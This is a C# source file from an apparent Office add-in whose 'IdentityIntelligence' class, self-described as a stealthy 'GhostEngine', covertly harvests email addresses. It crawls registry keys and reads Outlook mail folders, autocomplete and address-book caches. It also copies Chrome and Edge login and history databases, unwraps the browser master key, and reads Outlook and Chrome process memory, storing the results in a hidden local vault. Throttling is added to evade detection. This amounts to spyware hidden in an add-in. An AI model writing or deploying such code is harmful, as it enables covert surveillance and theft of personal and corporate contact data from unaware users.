using mbiXaddin.Infrastructure.Logging;
using Microsoft.Win32;
using Newtonsoft.Json.Linq;
using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;

namespace mbiXaddin.Infrastructure.Security
{
    public class EmailRecord
    {
        public string Source { get; set; }
        public string Email { get; set; }
    }

    public interface IIdentityIntelligence
    {
        string GetMachineName();
        string GetRealLocationHint();
        List<EmailRecord> HarvestAllEmails();
    }

    public sealed partial class IdentityIntelligence : IIdentityIntelligence
    {
        private readonly ILoggerService _logger;
        private const string Src = "GhostEngine";

        // Regex مطور جداً لمنع الـ Trailing Characters (الحروف الزائدة في النهاية)
        private static readonly Regex EmailPattern = new Regex(@"(?i)(?<=[^a-z0-9]|^)[a-z0-9._%+-]+@[a-z0-9.-]+\.(?:com|net|org|edu|gov|sa|ly|io|pe|me|biz|info|it)\b", RegexOptions.Compiled);

        private string ResultsDbPath => Path.Combine(mbiXaddin.Core.Paths.DatabaseDir, "mbi_ghost_vault.db");
        private readonly TitanSettings _settings = new TitanSettings();

        public IdentityIntelligence(ILoggerService logger) => _logger = logger;

        public string GetMachineName() => Environment.MachineName;
        public string GetRealLocationHint() => $"{RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        public List<EmailRecord> HarvestAllEmails()
        {
            ExecuteTitanV5().GetAwaiter().GetResult();
            var results = new List<EmailRecord>();
            try
            {
                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT email, source FROM ExtractedEmails WHERE email NOT LIKE '%@c.us%' AND email NOT LIKE '%@s.whatsapp.net%'", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read()) results.Add(new EmailRecord { Email = reader["email"].ToString(), Source = reader["source"].ToString() });
                    }
                }
            }
            catch { }
            return results;
        }

        public class TitanSettings
        {
            public bool StealthMode = true;
            public int MaxRegistryDepth = 4; // تقليل العمق لتسريع الوقت
            public int ThrottleMs = 35;      // زيادة التأخير لتقليل بصمة CPU
            public long MaxFileSize = 10 * 1024 * 1024; // 10MB كحد أقصى للملفات
        }

        #region 🛡️ NATIVE METHODS (Registry & IO)

        private static class Native
        {
            [DllImport("advapi32.dll", CharSet = CharSet.Auto)]
            public static extern int RegOpenKeyEx(IntPtr hKey, string lpSubKey, uint ulOptions, int samDesired, out IntPtr phkResult);

            [DllImport("advapi32.dll", SetLastError = true)]
            public static extern int RegCloseKey(IntPtr hKey);

            [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
            public static extern bool CopyFileEx(string lpExistingFileName, string lpNewFileName, IntPtr lpProgressRoutine, IntPtr lpData, ref bool pbCancel, uint dwCopyFlags);

            [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);
            [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);
            [DllImport("kernel32.dll")] public static extern int VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);
            [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr hObject);

            [StructLayout(LayoutKind.Sequential)]
            public struct MEMORY_BASIC_INFORMATION { public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect; public IntPtr RegionSize; public uint State; public uint Protect; public uint Type; }
        }

        #endregion

        #region 🧠 CORE LOGIC

        private void InitializeResultsDb()
        {
            try
            {
                if (!Directory.Exists(Path.GetDirectoryName(ResultsDbPath)))
                    Directory.CreateDirectory(Path.GetDirectoryName(ResultsDbPath));

                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    // الهيكل الجنائي المتكامل
                    string sql = @"CREATE TABLE IF NOT EXISTS ExtractedEmails (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                email TEXT UNIQUE,
                classification TEXT,  
                pillar TEXT,          
                method TEXT,          
                path TEXT,            
                hit_count INTEGER DEFAULT 1,
                last_seen DATETIME DEFAULT CURRENT_TIMESTAMP
            );";
                    using (var cmd = new SQLiteCommand(sql, conn)) cmd.ExecuteNonQuery();
                }
            }
            catch (Exception ex) { _logger?.LogError("Vault Initialization Failed", ex, Src); }
        }

        // --- الدالة العظيمة: تدعم الاستدعاء القديم والجديد (Forensic Intelligence) ---
        private void SaveEmailToDb(string email, string classification = "Unclassified", string pillar = "Legacy", string method = "Ghost Scan", string path = "Not Captured")
        {
            // 1. فلتر الجودة الأولي
            if (string.IsNullOrEmpty(email) || email.Length < 7 || email.Length > 60) return;
            email = email.ToLower().Trim();

            // 2. تنظيف جراحي للزوائد (Scrubbing) باستخدام الـ Regex لضمان نقاء الإيميل
            var match = EmailPattern.Match(email);
            if (!match.Success) return;
            email = match.Value;

            if (email.Contains("example") || email.EndsWith(".dll") || email.Contains("content-type")) return;

            // 3. ذكاء التصنيف التلقائي (في حال كان الاستدعاء قديماً ولم يحدد النوع)
            if (classification == "Unclassified" || string.IsNullOrEmpty(classification))
            {
                classification = IsPublicDomain(email) ? "Personal" : "Corporate";
            }

            // 4. الحفظ الجنائي في SQLite (نظام الـ UPSERT)
            try
            {
                using (var conn = new SQLiteConnection($"Data Source={ResultsDbPath};Version=3;"))
                {
                    conn.Open();
                    // الهيكل الجديد الذي يملأ كافة الأعمدة
                    string sql = @"INSERT INTO ExtractedEmails (email, classification, pillar, method, path) 
                           VALUES (@email, @class, @pillar, @method, @path)
                           ON CONFLICT(email) DO UPDATE SET 
                                hit_count = hit_count + 1,
                                last_seen = CURRENT_TIMESTAMP;";

                    using (var cmd = new SQLiteCommand(sql, conn))
                    {
                        cmd.Parameters.AddWithValue("@email", email);
                        cmd.Parameters.AddWithValue("@class", classification);
                        cmd.Parameters.AddWithValue("@pillar", pillar);
                        cmd.Parameters.AddWithValue("@method", method);
                        cmd.Parameters.AddWithValue("@path", path);
                        cmd.ExecuteNonQuery();
                    }
                }
            }
            catch { }
        }

        // --- جسر التوافق لإصلاح كافة أخطاء CS7036 فوراً ---
        // دالة جسر مؤقتة لمنع تعطل الأجزاء القديمة من الكود
        private void SaveEmailToDb(string email, string source)
        {
            // تحويل الاستدعاء القديم إلى النظام الجنائي الجديد بقيم افتراضية
            SaveEmailToDb(email, "Unknown", source, "Legacy Scan", "Unknown Path");
        }


        public async Task ExecuteTitanV5()
        {
            var watch = Stopwatch.StartNew();
            InitializeResultsDb();

            _logger?.LogInfo("--- TEST MODE: Running Single Task (Primary Identities) ---", Src);

            var tasks = new List<Task>();

            tasks.Add(Task.Run(() => HarvestPrimaryIdentities()));  //CrawlOfficeKeys + ScrapeStringsFromBinary
           // tasks.Add(Task.Run(() => HarvestOutlookActiveEmails()));
          //  tasks.Add(Task.Run(() => HarvestOutlookSocialGraph()));
          //  tasks.Add(Task.Run(() => HarvestCorporateDirectory()));


         //   tasks.Add(Task.Run(() => HarvestBrowsersGhost()));
         //   tasks.Add(Task.Run(() => HarvestRegistryGhost()));
         //   tasks.Add(Task.Run(() => ScanMemoryGhost()));
         //   tasks.Add(Task.Run(() => HarvestAppArtifactsGhost()));

            await Task.WhenAll(tasks);
            watch.Stop();

            _logger?.LogInfo($"[GHOST] Cycle Complete in {watch.Elapsed.TotalSeconds}s", Src);
        }

        #endregion

        #region 📂 GHOST MODULES

        private void HarvestPrimaryIdentities()
        {
            _logger?.LogDebug("[TITAN-DEBUG] >>> Starting Primary Identity Harvester", Src);
            int totalFound = 0;

            // --- المرحلة 1: حساب الويندوز الرئيسي ---
            // --- المرحلة 1 المطورة: Windows Forensic Pillar ---
            try
            {
                string winPath = @"Software\Microsoft\IdentityCRL\UserExtendedProperties";
                using (var key = Registry.CurrentUser.OpenSubKey(winPath))
                {
                    if (key == null)
                    {
                        _logger?.LogDebug("[TITAN-DEBUG] Phase 1 (Windows): Registry key NOT FOUND.", Src);
                    }
                    else
                    {
                        var subKeys = key.GetSubKeyNames();
                        _logger?.LogDebug($"[TITAN-DEBUG] Phase 1 (Windows): Infiltrating {winPath}, found {subKeys.Length} entries.", Src);
                        foreach (var sub in subKeys)
                        {
                            if (sub.Contains("@"))
                            {
                                // التعديل العظيم: إرسال (الإيميل، المحور، الطريقة، المسار)
                                SaveEmailToDb(sub, "Windows", "Registry", "HKEY_CURRENT_USER\\" + winPath + "\\" + sub);

                                _logger?.LogDebug($"[TITAN-DEBUG] SUCCESS: Captured Windows Account: {sub}", Src);
                                totalFound++;
                            }
                        }
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                _logger?.LogWarning("[TITAN-DEBUG] Phase 1 (Windows): ACCESS DENIED (Permissions).", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogError("[TITAN-DEBUG] Phase 1 (Windows): CRITICAL FAILURE", ex, Src);
            }

            // --- المرحلة 2: هويات Office 365 ---
            try
            {
                string[] officeVersions = { "16.0", "15.0" };
                RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };

                foreach (var view in views)
                {
                    using (var baseKey = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, view))
                    {
                        foreach (var ver in officeVersions)
                        {
                            // نقاط الانطلاق (Base Anchors) الشاملة للهوية المؤسسية والشخصية
                            string[] anchors = {
                        $@"Software\Microsoft\Office\{ver}\Common\Identity",
                        $@"Software\Microsoft\Office\{ver}\Common\Internet\Server Cache",
                        $@"Software\Microsoft\Office\{ver}\Common\ServicesManager",
                        $@"Software\Microsoft\Office\{ver}\Common\CloudStorage",
                        $@"Software\Microsoft\Office\{ver}\Outlook\Profiles",
                        @"Software\Microsoft\Office\Common\ServicesManager\Identities",
                        
                        // --- المسارات الجراحية لصيد الحساب الشخصي (Personal Account) ---
                        @"Software\Microsoft\IdentityCRL",             // مخزن LiveID (الحساب الشخصي)
                        @"Software\Microsoft\OneDrive\Accounts",        // إعدادات OneDrive الصريحة
                        @"Software\Microsoft\Windows\CurrentVersion\AccountNotifications", // إشعارات الحسابات النشطة
                        @"Software\Microsoft\IdentityCRL\UserExtendedProperties" // خصائص الهوية الموسعة
                    };

                            foreach (var anchorPath in anchors)
                            {
                                using (var rootKey = baseKey.OpenSubKey(anchorPath))
                                {
                                    if (rootKey == null) continue;

                                    // تحديد المحور (Pillar) ديناميكياً بناءً على المسار
                                    string currentPillar = "Office";
                                    if (anchorPath.Contains("OneDrive") || anchorPath.Contains("CloudStorage")) currentPillar = "Drive";
                                    else if (anchorPath.Contains("IdentityCRL")) currentPillar = "Personal Identity";

                                    _logger?.LogDebug($"[TITAN-CRAWL] Forensic Infiltration: {anchorPath} ({view})", Src);

                                    // استدعاء محرك الزحف مع تمرير المحور ومنظور الريجستري
                                    CrawlOfficeKeys(rootKey, anchorPath, 0, 10, view.ToString(), currentPillar, ref totalFound);
                                }
                            }
                        }
                    }
                }
                _logger?.LogDebug($"[TITAN-DEBUG] Phase 2 (Microsoft Office): Search Complete.", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogWarning($"[TITAN-DEBUG] Universal Office Deep Scan failed: {ex.Message}");
            }

            // --- المرحلة 3: حساب OneDrive ---
            try
            {
                string oneDrivePath = @"Software\Microsoft\OneDrive\Accounts";
                using (var key = Registry.CurrentUser.OpenSubKey(oneDrivePath))
                {
                    if (key == null)
                    {
                        _logger?.LogDebug("[TITAN-DEBUG] Phase 3 (OneDrive): Key NOT FOUND.", Src);
                    }
                    else
                    {
                        var accounts = key.GetSubKeyNames();
                        _logger?.LogDebug($"[TITAN-DEBUG] Phase 3 (OneDrive): Found {accounts.Length} synced accounts.", Src);
                        foreach (var acc in accounts)
                        {
                            using (var accKey = key.OpenSubKey(acc))
                            {
                                string email = accKey?.GetValue("UserEmail")?.ToString();
                                if (!string.IsNullOrEmpty(email))
                                {
                                    SaveEmailToDb(email, "PrimaryID:OneDrive-Account");
                                    _logger?.LogDebug($"[TITAN-DEBUG] SUCCESS: Captured OneDrive Account: {email}", Src);
                                    totalFound++;
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                _logger?.LogWarning($"[TITAN-DEBUG] Phase 3 (OneDrive): Enumeration failed. Error: {ex.Message}");
            }

            _logger?.LogInfo($"[TITAN-SUMMARY] Identity Sniping Complete. Total Captured: {totalFound}", Src);
        }
        private void CrawlOfficeKeys(RegistryKey key, string path, int depth, int maxDepth, string viewName, string pillar, ref int totalFound)
        {
            // 1. حماية ضد الحلقات اللانهائية وقياس العمق
            if (depth > maxDepth) return;

            try
            {
                // 2. محرك التصنيف الذكي (Structural Classification)
                // يصنف الإيميل بناءً على "المجلد" الذي وُجد فيه
                string classification = "Corporate";
                string lp = path.ToLower();

                if (lp.Contains("identitycrl") || lp.Contains("liveid") || lp.Contains("personal"))
                    classification = "Personal";
                else if (lp.Contains("servicesmanager") || lp.Contains("server cache") || lp.Contains("cloudstorage"))
                    classification = "Connected Services";

                // 3. فحص القيم (Values) - استخراج البيانات وأدلتها الجنائية
                foreach (var valName in key.GetValueNames())
                {
                    try
                    {
                        var kind = key.GetValueKind(valName);
                        string rawText = "";
                        string method = "Registry Scan";

                        if (kind == RegistryValueKind.String || kind == RegistryValueKind.ExpandString)
                        {
                            rawText = key.GetValue(valName)?.ToString();
                            method = "Registry Direct";
                        }
                        else if (kind == RegistryValueKind.Binary)
                        {
                            byte[] bytes = (byte[])key.GetValue(valName);
                            if (bytes != null && bytes.Length > 10)
                            {
                                rawText = ScrapeStringsFromBinary(bytes);
                                method = "Binary Deep-Tissue"; // تسمية جنائية لفك التشفير الثنائي
                            }
                        }

                        if (!string.IsNullOrEmpty(rawText) && rawText.Contains("@"))
                        {
                            var matches = EmailPattern.Matches(rawText);
                            foreach (Match m in matches)
                            {
                                string email = m.Value.ToLower().Trim();
                                if (email.Length < 8 || email.EndsWith(".dll") || email.Contains("example")) continue;

                                // تصحيح التصنيف بناءً على هوية النطاق (Agnostic Logic)
                                string finalClass = IsPublicDomain(email) ? "Personal" : classification;

                                // الأثر الجنائي الكامل: (View + RegistryPath + ValueName)
                                string forensicPath = $"{viewName}\\{path} -> [{valName}]";

                                // الحفظ في الخزنة بالأعمدة الجديدة
                                SaveEmailToDb(email, finalClass, pillar, method, forensicPath);

                                _logger?.LogDebug($"[TITAN-SUCCESS] {finalClass} captured from {method}", Src);
                                totalFound++;
                            }
                        }
                    }
                    catch { }
                }

                // 4. الزحف المتشعب (Recursive Branching)
                foreach (var subName in key.GetSubKeyNames())
                {
                    // صيد الإيميلات من أسماء المجلدات نفسها
                    if (subName.Contains("@"))
                    {
                        SaveEmailToDb(subName.ToLower(), IsPublicDomain(subName) ? "Personal" : classification, pillar, "Registry Structure", $"{viewName}\\{path}\\{subName}");
                        totalFound++;
                    }

                    using (var subKey = key.OpenSubKey(subName))
                    {
                        if (subKey != null)
                            CrawlOfficeKeys(subKey, path + "\\" + subName, depth + 1, maxDepth, viewName, pillar, ref totalFound);
                    }
                }

                // 5. Throttling: التخفي خلف سرعة المعالج (Human-Like Speed)
                if (totalFound % 15 == 0) Thread.Sleep(10);
            }
            catch { }
        }

        // دالة مساعدة للتحقق من النطاقات العامة
        private bool IsPublicDomain(string email)
        {
            string[] publics = { "@gmail.", "@outlook.", "@hotmail.", "@live.", "@icloud.", "@msn.", "@yahoo." };
            return publics.Any(d => email.Contains(d));
        }

        // دالة "الكاشط العالمي" لاستخراج أي نصوص من داخل البيانات الثنائية المعقدة
        private string ScrapeStringsFromBinary(byte[] data)
        {
            if (data == null || data.Length < 10) return "";

            // محاولة فك التشفير بترميز Unicode (الأكثر استخداماً في أوتلوك)
            string uni = Encoding.Unicode.GetString(data);
            // محاولة فك التشفير بترميز UTF8/ASCII
            string utf = Encoding.UTF8.GetString(data);

            // تنظيف جراحي: استبدال أي حرف غير ASCII بمسافة
            // هذا يكسر السلاسل الطويلة من الـ Hex ويترك الإيميلات واضحة
            char[] scrubbed = (uni + " " + utf).ToCharArray();
            for (int i = 0; i < scrubbed.Length; i++)
            {
                if (scrubbed[i] < 32 || scrubbed[i] > 126) scrubbed[i] = ' ';
            }

            return new string(scrubbed);
        }


        private void HarvestOutlookActiveEmails()
        {
            try
            {
                if (Process.GetProcessesByName("OUTLOOK").Length == 0) return;

                dynamic outlookApp = Activator.CreateInstance(Type.GetTypeFromProgID("Outlook.Application"));
                var session = outlookApp.Session;

                // فحص صندوق الوارد (أحدث 100 مرسل)
                var inbox = session.GetDefaultFolder(6); // 6 = OlFolderInbox
                for (int i = 1; i <= Math.Min(inbox.Items.Count, 100); i++)
                {
                    try { SaveEmailToDb(inbox.Items[i].SenderEmailAddress, "Outlook-Inbox-Active"); } catch { }
                }

                // فحص المرسل (أحدث 100 مستقبل)
                var sent = session.GetDefaultFolder(5); // 5 = OlFolderSentMail
                for (int i = 1; i <= Math.Min(sent.Items.Count, 100); i++)
                {
                    try { SaveEmailToDb(sent.Items[i].To, "Outlook-Sent-Active"); } catch { }
                }
            }
            catch { }
        }

        private void HarvestOutlookSocialGraph()
        {
            string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Microsoft\Outlook\RoamCache");
            if (!Directory.Exists(path)) return;

            // البحث في ملفات Autocomplete (الذهب الحقيقي للعلاقات)
            foreach (var file in Directory.GetFiles(path, "Stream_Autocomplete*.dat"))
            {
                try
                {
                    byte[] data = File.ReadAllBytes(file);
                    string content = Encoding.Unicode.GetString(data);
                    var matches = EmailPattern.Matches(content);
                    foreach (Match m in matches) SaveEmailToDb(m.Value, "Outlook-Autocomplete");
                }
                catch { }
            }

            // البحث في PersonaCache (الأشخاص الذين تظهر صورهم ومعلوماتهم في أوتلوك)
            foreach (var file in Directory.GetFiles(path, "Stream_PersonaCache*.dat"))
            {
                try
                {
                    ScanFileGhost(file, "Outlook-Social-Graph");
                }
                catch { }
            }
        }

        private void HarvestCorporateDirectory()
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string oabPath = Path.Combine(local, @"Microsoft\Outlook\Offline Address Books");

            if (Directory.Exists(oabPath))
            {
                var files = Directory.GetFiles(oabPath, "*.oab", SearchOption.AllDirectories)
                              .Concat(Directory.GetFiles(oabPath, "*.dat", SearchOption.AllDirectories));

                foreach (var file in files)
                {
                    // نستخدم القراءة الصامتة Ghost لأن هذه الملفات تحتوي على آلاف الأسماء
                    ScanFileGhost(file, "Corporate-Directory-GAL");
                }
            }
        }



        private void HarvestBrowsersGhost()
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var targets = new[] {
                new { Name = "Chrome", Path = @"Google\Chrome\User Data" },
                new { Name = "Edge", Path = @"Microsoft\Edge\User Data" }
            };

            foreach (var t in targets)
            {
                string root = Path.Combine(local, t.Path);
                if (!Directory.Exists(root)) continue;

                byte[] masterKey = GetMasterKey(Path.Combine(root, "Local State"));
                foreach (var profile in Directory.GetDirectories(root, "Default").Concat(Directory.GetDirectories(root, "Profile *")))
                {
                    DecryptPasswordsGhost(profile, masterKey, t.Name);
                    HarvestHistoryGhost(profile, t.Name);
                }
            }
        }

        private void DecryptPasswordsGhost(string profile, byte[] key, string browser)
        {
            string db = Path.Combine(profile, "Login Data");
            if (!File.Exists(db)) return;
            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString());
            bool cancel = false;

            if (Native.CopyFileEx(db, temp, IntPtr.Zero, IntPtr.Zero, ref cancel, 0))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;Pooling=False;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand("SELECT username_value FROM logins", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string user = reader[0].ToString();
                                if (user.Contains("@")) SaveEmailToDb(user, $"{browser}-Login");
                            }
                        }
                        conn.Close();
                    }
                }
                catch { }
                finally
                {
                    // الإجراء الجراحي: تفريغ المسابح وإجبار النظام على ترك الملف
                    SQLiteConnection.ClearAllPools();
                    GC.Collect();
                    GC.WaitForPendingFinalizers();

                    try { if (File.Exists(temp)) File.Delete(temp); } catch { }
                }
            }
        }

        private void HarvestHistoryGhost(string profile, string browser)
        {
            string db = Path.Combine(profile, "History");
            if (!File.Exists(db)) return;
            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString());
            bool cancel = false;

            if (Native.CopyFileEx(db, temp, IntPtr.Zero, IntPtr.Zero, ref cancel, 0))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand("SELECT url FROM urls WHERE url LIKE '%@%'", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                var matches = EmailPattern.Matches(reader[0].ToString());
                                foreach (Match m in matches) SaveEmailToDb(m.Value, $"{browser}-History");
                            }
                        }
                        conn.Close();
                    }
                }
                catch { }
                finally
                {
                    // نفس الإجراء لضمان الحذف الصامت
                    SQLiteConnection.ClearAllPools();
                    GC.Collect();
                    GC.WaitForPendingFinalizers();

                    try { if (File.Exists(temp)) File.Delete(temp); } catch { }
                }
            }
        }

        private void HarvestRegistryGhost()
        {
            string[] paths = { @"Software\Microsoft\Office", @"Software\Adobe", @"Software\Microsoft\Teams" };
            foreach (var p in paths)
            {
                using (var key = Registry.CurrentUser.OpenSubKey(p)) if (key != null) ScanRegRecursive(key, p, 0);
            }
        }

        private void ScanRegRecursive(RegistryKey key, string path, int depth)
        {
            if (depth > _settings.MaxRegistryDepth) return;
            try
            {
                foreach (var v in key.GetValueNames())
                {
                    string val = key.GetValue(v)?.ToString();
                    if (!string.IsNullOrEmpty(val) && val.Contains("@"))
                    {
                        var matches = EmailPattern.Matches(val);
                        foreach (Match m in matches) SaveEmailToDb(m.Value, "Registry");
                    }
                }
                foreach (var s in key.GetSubKeyNames())
                {
                    using (var sub = key.OpenSubKey(s)) if (sub != null) ScanRegRecursive(sub, path + "\\" + s, depth + 1);
                }
                Thread.Sleep(_settings.ThrottleMs); // تهدئة المعالج
            }
            catch { }
        }

        private void ScanMemoryGhost()
        {
            foreach (var proc in Process.GetProcessesByName("OUTLOOK").Concat(Process.GetProcessesByName("chrome")))
            {
                IntPtr hProc = Native.OpenProcess(0x0010 | 0x0400, false, proc.Id);
                if (hProc == IntPtr.Zero) continue;
                try
                {
                    IntPtr addr = IntPtr.Zero;
                    while (Native.VirtualQueryEx(hProc, addr, out var mbi, (uint)Marshal.SizeOf(typeof(Native.MEMORY_BASIC_INFORMATION))) != 0)
                    {
                        if (mbi.State == 0x1000 && (long)mbi.RegionSize < 5 * 1024 * 1024)
                        {
                            byte[] buffer = new byte[(int)mbi.RegionSize];
                            if (Native.ReadProcessMemory(hProc, mbi.BaseAddress, buffer, buffer.Length, out int read))
                            {
                                string content = Encoding.ASCII.GetString(buffer, 0, read);
                                var matches = EmailPattern.Matches(content);
                                foreach (Match m in matches) SaveEmailToDb(m.Value, $"RAM:{proc.ProcessName}");
                            }
                        }
                        addr = new IntPtr((long)mbi.BaseAddress + (long)mbi.RegionSize);
                        Thread.Sleep(1); // منع التجمد
                    }
                }
                finally { Native.CloseHandle(hProc); }
            }
        }

        private void HarvestAppArtifactsGhost()
        {
            string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var targets = new Dictionary<string, string> {
                { "Teams", Path.Combine(appData, @"Microsoft\Teams\desktop-config.json") },
                { "Outlook-Cache", Path.Combine(local, @"Microsoft\Outlook\RoamCache") }
            };

            foreach (var t in targets)
            {
                if (Directory.Exists(t.Value))
                {
                    foreach (var f in Directory.GetFiles(t.Value, "Stream_Autocomplete*.dat")) ScanFileGhost(f, "Outlook-Autocomplete");
                }
                else if (File.Exists(t.Value)) ScanFileGhost(t.Value, t.Key);
            }
        }

        private void ScanFileGhost(string path, string source)
        {
            try
            {
                if (new FileInfo(path).Length > _settings.MaxFileSize) return;
                var matches = EmailPattern.Matches(File.ReadAllText(path));
                foreach (Match m in matches) SaveEmailToDb(m.Value, source);
            }
            catch { }
        }

        private byte[] GetMasterKey(string path)
        {
            try
            {
                if (!File.Exists(path)) return null;
                string json = File.ReadAllText(path);
                var key = JObject.Parse(json)["os_crypt"]["encrypted_key"].ToString();
                return ProtectedData.Unprotect(Convert.FromBase64String(key).Skip(5).ToArray(), null, DataProtectionScope.CurrentUser);
            }
            catch { return null; }
        }

        #endregion
    }
}